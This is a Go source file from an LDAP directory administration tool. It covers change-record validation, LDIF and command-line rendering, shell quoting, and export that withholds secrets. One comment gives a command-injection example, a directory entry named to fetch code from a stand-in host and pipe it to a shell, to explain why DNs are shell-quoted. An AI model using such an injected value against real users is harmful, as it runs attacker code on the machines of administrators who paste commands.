package directory

import (
	"errors"
	"fmt"
	"regexp"
	"sort"
	"strings"

	"github.com/hazame-hub/alder/internal/dn"
	"github.com/hazame-hub/alder/internal/ldif"
	"github.com/hazame-hub/alder/internal/schema"
)

// ChangeType is the kind of modification a ChangeRecord describes.
type ChangeType string

// The change types.
const (
	ChangeAdd    ChangeType = "add"
	ChangeModify ChangeType = "modify"
	ChangeDelete ChangeType = "delete"
	ChangeModRDN ChangeType = "modrdn"
	// ChangeSetPassword is an RFC 3062 Password Modify extended operation.
	//
	// It is a ChangeRecord so that it goes through Session.Apply like every
	// other write, but it is not a modify and it has no LDIF representation.
	// Rendering it as "replace: userPassword" would be a lie: the server picks
	// the hashing scheme and applies its own password policy, and what actually
	// crosses the wire is an extended request, not a modification.
	ChangeSetPassword ChangeType = "setpassword"
)

// ModOp is the operation of one modification.
type ModOp string

// The modification operations.
const (
	ModAdd     ModOp = "add"
	ModDelete  ModOp = "delete"
	ModReplace ModOp = "replace"
)

// Mod is one modification within a ChangeRecord.
//
// A delete with no values removes the whole attribute; a delete with values
// removes exactly those.
type Mod struct {
	Op     ModOp
	Name   string
	Values [][]byte
}

// ChangeRecord is the single representation of a directory modification.
//
// Every mutation in the application is expressed as one of these before it is
// applied. It renders to LDIF, it renders to an Ansible task, and it is what
// the user confirms in the preview modal. Session.Apply is the only code path
// that writes to a directory and it takes exactly this.
type ChangeRecord struct {
	DN   dn.DN
	Type ChangeType

	// Mods applies to ChangeModify.
	Mods []Mod

	// Attrs applies to ChangeAdd: the attributes of the new entry, in order.
	Attrs []Attribute

	// NewRDN, DeleteOldRDN and NewSuperior apply to ChangeModRDN.
	NewRDN       string
	DeleteOldRDN bool
	NewSuperior  dn.DN

	// NewPassword applies to ChangeSetPassword. It is the one field on this
	// struct that must never be rendered, logged, or returned to a client;
	// LDIF(), AnsibleTask() and Summary() all substitute a placeholder.
	NewPassword string

	// PasswordAtApply marks a ChangeSetPassword planned without its password,
	// which is supplied when the change is applied (a saved plan carries the
	// change, never the secret). Only a plan is made from such a record:
	// Validate refuses it, so nothing applies it.
	PasswordAtApply bool
}

// Attribute is an attribute description and its values, in the order they
// should be written.
type Attribute struct {
	Name   string
	Values [][]byte
}

// ErrEmptyChange reports a modify that would send nothing to the server.
//
// This matters more than it looks: an editor that produces an empty modify when
// the user changed nothing will happily "apply" a no-op and report success,
// which teaches the user that the confirm button is meaningless.
var ErrEmptyChange = errors.New("directory: the change contains no modifications")

// ValidatePlanned is Validate for a record that is only planned: a password
// change may leave its password to be supplied at apply.
func (c ChangeRecord) ValidatePlanned() error {
	if c.Type == ChangeSetPassword && c.PasswordAtApply {
		if c.NewPassword != "" {
			return errors.New("directory: a password change supplied at apply carries a password")
		}
		if c.DN.IsEmpty() {
			return errors.New("directory: a change requires a DN")
		}
		return nil
	}
	if c.PasswordAtApply {
		return fmt.Errorf("directory: only a password change is supplied at apply, not a %s", c.Type)
	}
	return c.Validate()
}

// Validate checks a change record before it is rendered or applied.
func (c ChangeRecord) Validate() error {
	if c.DN.IsEmpty() {
		return errors.New("directory: a change requires a DN")
	}
	switch c.Type {
	case ChangeAdd:
		if len(c.Attrs) == 0 {
			return errors.New("directory: an add requires at least one attribute")
		}
		var hasObjectClass bool
		for _, a := range c.Attrs {
			if err := dn.ValidateType(a.Name); err != nil {
				return err
			}
			if len(a.Values) == 0 {
				return fmt.Errorf("directory: attribute %q has no values", a.Name)
			}
			if equalFoldASCII(schema.BaseName(a.Name), "objectClass") {
				hasObjectClass = true
			}
		}
		if !hasObjectClass {
			return errors.New("directory: an add requires an objectClass")
		}
	case ChangeModify:
		if len(c.Mods) == 0 {
			return ErrEmptyChange
		}
		for _, m := range c.Mods {
			if err := dn.ValidateType(m.Name); err != nil {
				return err
			}
			switch m.Op {
			case ModAdd:
				if len(m.Values) == 0 {
					return fmt.Errorf("directory: add %s: an add requires at least one value", m.Name)
				}
			case ModDelete, ModReplace:
			default:
				return fmt.Errorf("directory: unknown modification %q", m.Op)
			}
		}
	case ChangeDelete:
		// Nothing beyond the DN.
	case ChangeSetPassword:
		if c.NewPassword == "" {
			return errors.New("directory: a password change requires a new password")
		}
		if c.PasswordAtApply {
			return errors.New("directory: a password change supplied at apply carries a password")
		}
	case ChangeModRDN:
		if c.NewRDN == "" {
			return errors.New("directory: a rename requires a new RDN")
		}
		parsed, err := dn.Parse(c.NewRDN)
		if err != nil {
			return fmt.Errorf("directory: new RDN: %w", err)
		}
		if len(parsed) != 1 {
			return fmt.Errorf("directory: new RDN %q is a DN, not a single RDN", c.NewRDN)
		}
	default:
		return fmt.Errorf("directory: unknown change type %q", c.Type)
	}
	return nil
}

// Target returns the DN the entry will have after the change, which differs
// from DN only for a rename. The UI navigates to it after applying.
func (c ChangeRecord) Target() (dn.DN, error) {
	if c.Type != ChangeModRDN {
		return c.DN, nil
	}
	rdn, err := dn.Parse(c.NewRDN)
	if err != nil {
		return nil, fmt.Errorf("directory: new RDN: %w", err)
	}
	parent := c.DN.Parent()
	if len(c.NewSuperior) > 0 {
		parent = c.NewSuperior
	}
	return parent.Child(rdn[0]), nil
}

// ldifRecord converts to the LDIF package's representation. It is the only
// place the two are mapped, so the LDIF a user confirms and the operation the
// server receives cannot describe different things.
func (c ChangeRecord) ldifRecord() *ldif.Record {
	r := &ldif.Record{DN: c.DN}
	switch c.Type {
	case ChangeAdd:
		r.Change = ldif.ChangeAdd
		for _, a := range c.Attrs {
			r.Attrs = append(r.Attrs, ldif.Attribute{Name: a.Name, Values: a.Values})
		}
	case ChangeModify:
		r.Change = ldif.ChangeModify
		for _, m := range c.Mods {
			r.Mods = append(r.Mods, ldif.Mod{Op: ldifModOp(m.Op), Name: m.Name, Values: m.Values})
		}
	case ChangeDelete:
		r.Change = ldif.ChangeDelete
	case ChangeModRDN:
		r.Change = ldif.ChangeModRDN
		r.NewRDN = c.NewRDN
		r.DeleteOldRDN = c.DeleteOldRDN
		r.NewSuperior = c.NewSuperior
	}
	return r
}

func ldifModOp(op ModOp) ldif.ModOp {
	switch op {
	case ModDelete:
		return ldif.ModDelete
	case ModReplace:
		return ldif.ModReplace
	default:
		return ldif.ModAdd
	}
}

// passwordNotice is what the preview shows in place of LDIF for a password
// change. Showing "replace: userPassword" would describe a different operation
// than the one performed, and the whole point of the preview is that it does
// not.
// #nosec G101 -- prose shown in place of LDIF, containing no credential.
const passwordNotice = `# This is an LDAP Password Modify extended operation (RFC 3062),
# not a modification, so it has no LDIF representation. The server
# chooses the hashing scheme and applies its own password policy.
#
# The equivalent on the command line:
#
#   ldappasswd -H "$LDAP_URI" -D "$BIND_DN" -W -S %s
`

// passwordNoticeFor fills in the command line for one entry.
//
// The DN is quoted for a shell. RFC 4514 escaping leaves $, backticks,
// parentheses, | and & alone, so an entry named cn=$(curl evil|sh) rendered
// bare is a command that runs on the machine of whoever pastes it -- and the
// person resetting a password is rarely the person who named the entry.
func passwordNoticeFor(d dn.DN) string {
	return fmt.Sprintf(passwordNotice, ShellQuote(d.String()))
}

// safeUnquoted is the set a POSIX shell passes through untouched. Anything
// outside it is quoted rather than escaped character by character, which is
// both easier to get right and easier to read.
var safeUnquoted = regexp.MustCompile(`^[A-Za-z0-9_@%+=:,./-]+$`)

// ShellQuote makes one argument safe for a POSIX shell, for the command lines
// Alder shows beside what it does.
func ShellQuote(s string) string {
	if s == "" {
		return "''"
	}
	if safeUnquoted.MatchString(s) {
		return s
	}
	// Inside single quotes a shell honours nothing at all, so the only case to
	// handle is a single quote itself: close, emit an escaped one, reopen.
	return "'" + strings.ReplaceAll(s, "'", `'\''`) + "'"
}

// LDIF renders the change as an RFC 2849 change record.
//
// This is what the preview modal shows and what the confirm button confirms.
// Folding is disabled: the point of the preview is that a person reads it, and
// a value broken across lines at column 76 is harder to check, not easier.
func (c ChangeRecord) LDIF() string {
	if c.Type == ChangeSetPassword {
		return passwordNoticeFor(c.DN)
	}
	var b strings.Builder
	w := ldif.NewWriter(&b)
	w.LineWidth = -1
	_ = w.WriteRecord(c.ldifRecord())
	return b.String()
}

// LDIFFolded renders the change folded at the RFC's 76 columns, for download
// and for copying into a file that other tools will read.
func (c ChangeRecord) LDIFFolded() string {
	if c.Type == ChangeSetPassword {
		return passwordNoticeFor(c.DN)
	}
	var b strings.Builder
	w := ldif.NewWriter(&b)
	_ = w.WriteRecord(c.ldifRecord())
	return b.String()
}

// EntryLDIF renders an entry as an LDIF content record, for export.
//
// Sensitive attributes are omitted rather than exported. An LDIF export is a
// file that gets mailed, pasted into a ticket and committed to a repository,
// and userPassword hashes have no business in any of those.
func EntryLDIF(e *Entry) *ldif.Record {
	r := &ldif.Record{DN: e.DN}
	for _, name := range e.Order {
		if schema.IsSensitive(name) {
			continue
		}
		r.Attrs = append(r.Attrs, ldif.Attribute{Name: name, Values: e.Attributes[name]})
	}
	return r
}

// EntryLDIFWithSecrets is EntryLDIF including the sensitive attributes an
// export may carry. It exists for the case where the user is deliberately
// exporting an entry to recreate it elsewhere, and the caller must have asked
// for it explicitly.
//
// "The ones it may carry" is not "all of them", which is what this used to
// do. A UI audit ticked the box on a configuration entry and got the root
// password in plain text and the replication bind password inside an
// olcSyncrepl line -- from a screen that had just said "a secret; Alder never
// sends it to the browser", via a button that same screen recommended. See
// schema.Releasable: a password digest may travel, a usable credential may
// not.
//
// withheld names the attributes something was held back from, so the caller
// can say so rather than writing a quietly shorter file.
func EntryLDIFWithSecrets(e *Entry) (rec *ldif.Record, withheld []string) {
	r := &ldif.Record{DN: e.DN}
	seen := map[string]bool{}
	for _, name := range e.Order {
		values := e.Attributes[name]
		kept := make([][]byte, 0, len(values))
		for _, v := range values {
			if schema.Releasable(name, v) {
				kept = append(kept, v)
				continue
			}
			if !seen[name] {
				seen[name] = true
				withheld = append(withheld, name)
			}
		}
		// An attribute whose every value was held back is left out
		// altogether rather than written empty, which would read as "this
		// attribute is unset" to whatever consumes the file.
		if len(kept) > 0 {
			r.Attrs = append(r.Attrs, ldif.Attribute{Name: name, Values: kept})
		}
	}
	return r, withheld
}

// Summary is a one-line description of a change, for logs and for the list of
// pending changes. It never contains an attribute value.
func (c ChangeRecord) Summary() string {
	switch c.Type {
	case ChangeAdd:
		return fmt.Sprintf("add %s", c.DN)
	case ChangeDelete:
		return fmt.Sprintf("delete %s", c.DN)
	case ChangeSetPassword:
		// Never the value, at any level. This string reaches the log.
		return fmt.Sprintf("set the password of %s", c.DN)
	case ChangeModRDN:
		if len(c.NewSuperior) > 0 {
			return fmt.Sprintf("move %s to %s,%s", c.DN, c.NewRDN, c.NewSuperior)
		}
		return fmt.Sprintf("rename %s to %s", c.DN, c.NewRDN)
	case ChangeModify:
		names := make([]string, 0, len(c.Mods))
		seen := map[string]bool{}
		for _, m := range c.Mods {
			key := strings.ToLower(m.Name)
			if seen[key] {
				continue
			}
			seen[key] = true
			names = append(names, m.Name)
		}
		sort.Strings(names)
		return fmt.Sprintf("modify %s (%s)", c.DN, strings.Join(names, ", "))
	default:
		return fmt.Sprintf("%s %s", c.Type, c.DN)
	}
}

// AffectedAttributes returns the attribute names the change touches, sorted and
// deduplicated. The UI uses it to highlight the fields that will change.
func (c ChangeRecord) AffectedAttributes() []string {
	seen := map[string]string{}
	add := func(name string) {
		key := strings.ToLower(name)
		if _, ok := seen[key]; !ok {
			seen[key] = name
		}
	}
	for _, m := range c.Mods {
		add(m.Name)
	}
	for _, a := range c.Attrs {
		add(a.Name)
	}
	out := make([]string, 0, len(seen))
	for _, v := range seen {
		out = append(out, v)
	}
	sort.Strings(out)
	return out
}

// ErrWriteOutcomeUnknown is returned when a change could not be shown either
// to have been applied or not to have been.
//
// It is not "the change failed". The request may have reached the server and
// been applied before the connection went; the client cannot tell, and
// neither can the person, which is why this says so rather than guessing.
//
// It lives here rather than in the LDAP driver because it is a property of
// the Driver contract: any driver that can lose a connection with a write in
// flight owes its caller this answer, and nothing above the driver should
// have to know which one produced it.
//
// Whoever receives it has two jobs and only two: do not repeat the change,
// and find out what is actually true by reading the directory. internal/
// outcome does the second.
var ErrWriteOutcomeUnknown = errors.New(
	"directory: the connection was lost while the change was being sent, so whether " +
		"the directory applied it is unknown — Alder will not send it again by itself; " +
		"read the entry and, if the change is not there, apply it once more")

// ErrUnreachable reports that a session's directory stopped answering: its
// connection was lost and could not be opened again. Like
// ErrWriteOutcomeUnknown it belongs to the Driver contract, so the API can
// tell "the directory is down" from a fault in Alder without knowing which
// driver it is talking to.
var ErrUnreachable = errors.New("directory: the directory is not answering")

// ErrPagingCookieOutlived reports that a paging cookie can no longer continue
// its search: it was issued on another connection (another session, or this
// one before a reconnect), or the server refused it because another paged
// search on the connection replaced it. Nothing was read. A caller that knows
// how many entries came before can start again and step past them; anyone
// else has to start again from the first page.
var ErrPagingCookieOutlived = errors.New(
	"directory: the paging cookie no longer continues its search; it was issued on another " +
		"connection or outlived by another paged search on this one")
